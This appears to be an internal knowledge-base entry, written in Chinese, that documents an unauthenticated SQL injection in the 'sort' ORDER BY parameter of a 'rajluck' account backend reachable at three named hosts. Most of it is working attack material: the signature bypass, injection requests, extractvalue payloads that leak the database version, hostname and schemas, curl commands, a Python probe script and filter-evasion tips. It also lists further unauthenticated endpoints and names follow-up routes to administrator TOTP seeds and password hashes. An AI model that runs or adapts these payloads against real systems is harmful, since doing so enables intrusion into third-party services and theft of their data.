# rajluck 账号后端 /agent/teamDetailDay sort ORDER BY 注入（3 入口同一 p5 后端）

> 同族通用打法见 KB `nb9game-cc-account-api-teamdetailday-sort-order-by-sqli`（id 590）。
> 本条记录 **rajluck 品牌 p5 后端**的实测事实、形态差异与三个入口，复用时先按本条确认前缀与库集。

## 0. 一句话

`sort` 被原样拼进 `ORDER BY`，零凭据（query sign=md5("")、body sign=md5("AUTO,<uid>,0")）即可
`sort=desc'` 触发 500 + MySQL 1064 并回显完整 SQL/绝对路径；`extractvalue` 走 XPATH 报错通道
只读回读 version / database / RDS hostname / schema 清单。

## 1. 目标与形态

| 项 | 值 |
|---|---|
| 入口 A | `https://share-rxapq9cajg.rajluck.co/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e` |
| 入口 B（同代码第二入口） | `https://acc-sgh5gx1ayg.rajluck.co/api/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e` |
| 入口 C（新 zone，2026-11-06 新增） | `https://acc.rajluckacc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e` |
| 前置 | Cloudflare；A/B 需 socks5 出口回源（本环境 socks5h://127.0.0.1:10808）；**C 本机 `curl --noproxy "*"` 直连即可回源（实测）** |
| 路由形态 | A、C 为根级 `/agent/*`（无 `/api`），B 为 `/api/agent/*` |
| 后端 | MySQL 8.0.43，RDS hostname `ip-172-30-0-160`，当前库 `p5_cc-pay-center` |
| 可见 schema（6） | information_schema / performance_schema / p5_cc-account-center / p5_cc-admin-api(258 表) / p5_cc-pay-center / p5_cc-stat |

## 2. 签名口径

```
query: ?sign=md5("")           = d41d8cd98f00b204e9800998ecf8427e   # 中间件不校验
body : sign=md5(f"{ms},{uid},{search}")
       例 md5("AUTO,64099670,0") = 97b124c04a83cfde5404e85c185bafdc
```

`sort` 不在签名覆盖范围，只改 sort 不用重签。uid 无需真实存在。

## 3. 复现请求

### 3.1 基线

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <HOST>            # share-rxapq9cajg.rajluck.co / acc.rajluckacc.com 根级；acc-sgh5gx1ayg.rajluck.co 换 /api/agent/teamDetailDay
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期：`200 / 53B`

```json
{"code":0,"msg":"ok","data":{"has_more":0,"list":[]}}
```

### 3.2 注入判定（只改 sort）

```http
POST /agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e HTTP/1.1
Host: <HOST>
Content-Type: application/x-www-form-urlencoded

uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc
```

预期：`500 / ~7634B`

```
PDOException: SQLSTATE[42000]: Syntax error or access violation: 1064 ...
near '' limit 10 offset 0
# 栈尾: /cc-account-api/vendor/illuminate/database/Connection.php:423
```

### 3.3 报错回读（只读）

```http
sort=desc,extractvalue(1,concat(0x7e,version()))
sort=desc,extractvalue(1,concat(0x7e,database()))
sort=desc,extractvalue(1,concat(0x7e,(select variable_value from performance_schema.global_variables where variable_name=0x686f73746e616d65 limit 1)))
sort=desc,extractvalue(1,concat(0x7e,(select count(*) from information_schema.schemata)))
```

实测回显：

```
'~8.0.43'
'~p5_cc-pay-center'
'~ip-172-30-0-160'
'~6'
```

注意：直接 `@@hostname` / `user()` / `load_file` 被应用层过滤（返回 200/53B 正常 list），
读主机名必须走 `performance_schema.global_variables`。

schema 分片拼回（每片用 substr 分段）：
`information_schema, performance_schema, p5_cc-account-center, p5_cc-admin-api, p5_cc-pay-center, p5_cc-stat`
表数：p5_cc-admin-api=258、p5_cc-account-center=204。

### 3.4 入口 C（acc.rajluckacc.com）直连命令

CF 前置可回源，无需代理：

```bash
curl -k --ssl-no-revoke --noproxy "*" -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://acc.rajluckacc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc'
# 期望 200 53

curl -k --ssl-no-revoke --noproxy "*" -s -o /dev/null -w '%{http_code} %{size_download}\n' \
  -X POST 'https://acc.rajluckacc.com/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'uid=64099670&date=2026-11-06&agent1=0&agent2=0&field=3&sort=desc%27&page=1&search=0&ms=AUTO&sign=97b124c04a83cfde5404e85c185bafdc'
# 期望 500 ~7634
```

入口 C 的形态判定：`GET /` → `200/88B {"code":90,"msg":"System exception occurred, please contact customer service","data":{}}`
（Server: cloudflare）；`GET /zz9k2mx`、`GET /api/system/getInfo` → `200/31B {"code":100,"msg":"","data":{}}`
⇒ 根级路由、无 `/api` 前缀。

### 3.5 Python 骨架

```python
import hashlib, requests

HOST = "https://acc.rajluckacc.com"   # 或 share-rxapq9cajg.rajluck.co
URL  = HOST + "/agent/teamDetailDay?sign=d41d8cd98f00b204e9800998ecf8427e"

def probe(sort, uid="64099670", date="2026-11-06", search=0, ms="AUTO"):
    body = dict(uid=uid, date=date, agent1=0, agent2=0, field=3,
                sort=sort, page=1, search=search, ms=ms)
    body["sign"] = hashlib.md5(f"{ms},{uid},{search}".encode()).hexdigest()
    s = requests.Session()
    s.trust_env = False
    # 入口 C 直连可用空 proxies；A/B 若 403 再挂 socks5h
    s.proxies = {}
    r = s.post(URL, data=body, timeout=25)
    return r.status_code, len(r.content), r.text

print(probe("desc")[:2])                                                  # (200, 53)
print(probe("desc'")[0])                                                  # 500
print(probe("desc,extractvalue(1,concat(0x7e,version()))")[2][:200])      # '~8.0.43'
```

## 4. 判据 / 证伪

- 成立：基线 200/53B；`sort=desc'` → 500 + 1064，且回显里能看到 `order by ... desc'` 的拼接痕迹。
- 读数成立：version()/database()/hostname 三次请求结果稳定可重复。
- 不成立：`sort=desc'` 仍返回 200 正常 list；或 extractvalue 无 `XPATH syntax error` 回显；
  或 database() 不是 `p5_cc-pay-center`、hostname 不是 `ip-172-30-0-160`（说明打到别的实例）。
- 误报排除：把 sort 换成不存在的列名，若响应与基线逐字节同形，说明该参数未进 SQL。

## 5. 常见失败原因

| 现象 | 原因 / 处理 |
|---|---|
| 403 / 17B `error code: 1006` | 出口被 Cloudflare 拦 → 换 socks5h 出口；acc.rajluckacc.com 实测直连可过 |
| 404 / 548B nginx | 路径前缀错：A/C 是根级 `/agent/*`，B 是 `/api/agent/*` |
| 400 sign err | body 的 sign 顺序必须 `ms,uid,search`，且 query 侧要有 sign=md5("") |
| 200 空 list 以为无注入 | 被应用层黑名单静默回落（user()/@@/load_file 已知被拦）；先确认 desc' 能 500+1064 |
| 500 但无 SQL 回显 | 目标 debug 关闭；改布尔/时间盲，或放弃该点 |
| 只有 10 行 | 分页，按 `has_more=1` 递增 page |

## 6. 同 Host 附带未授权面（本轮只读验证，未深挖）

- `POST /index/index?sign=md5("")` → 200 / ~3192B 返回部署 README，含 `/www/wwwroot/cc-account-api*` 绝对路径。
- `POST /index/test` → 500 / ~2305B TypeError，暴露 `/cc-account-api/app/controller/IndexController.php:27`。
- `POST /login/loginGuest` → 无密钥签名即可签出游客 token（uid 为服务端分配的游客号）；本条目不保存 token 值。
- `GET /zz9k2mx`、`GET /api/system/getInfo` → 200/31B `{"code":100,"msg":"","data":{}}`（根级路由特征）。

## 7. 诚实边界

仅完成只读 SELECT/extractvalue 与无凭据 GET/POST；无写/DDL/DML/INTO OUTFILE、不堆叠语句、
未投业务数据、未尝试任何登录凭据。后续若要取管理员 TOTP 种子/口令哈希，按 KB 636/643/640
中已验证的 `p5_cc-admin-api` 表路径继续（本轮未做）。